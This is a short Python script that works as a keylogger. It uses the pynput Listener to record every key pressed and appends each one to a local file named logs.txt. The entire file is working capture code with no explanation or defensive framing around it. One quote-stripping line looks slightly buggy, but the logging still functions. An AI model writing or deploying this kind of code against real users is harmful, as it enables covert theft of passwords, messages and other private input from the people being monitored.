

from pynput.keyboard import Listener
def write_to_file (key):
    key_data = str(key)
    key_data = key_data.replace(" ' ","")
    if key_data == 'Key.space':
        key_data = ' '
    with open("logs.txt" ,'a') as f:
       f.write(key_data)
with Listener (on_press= write_to_file) as l:
    l.join()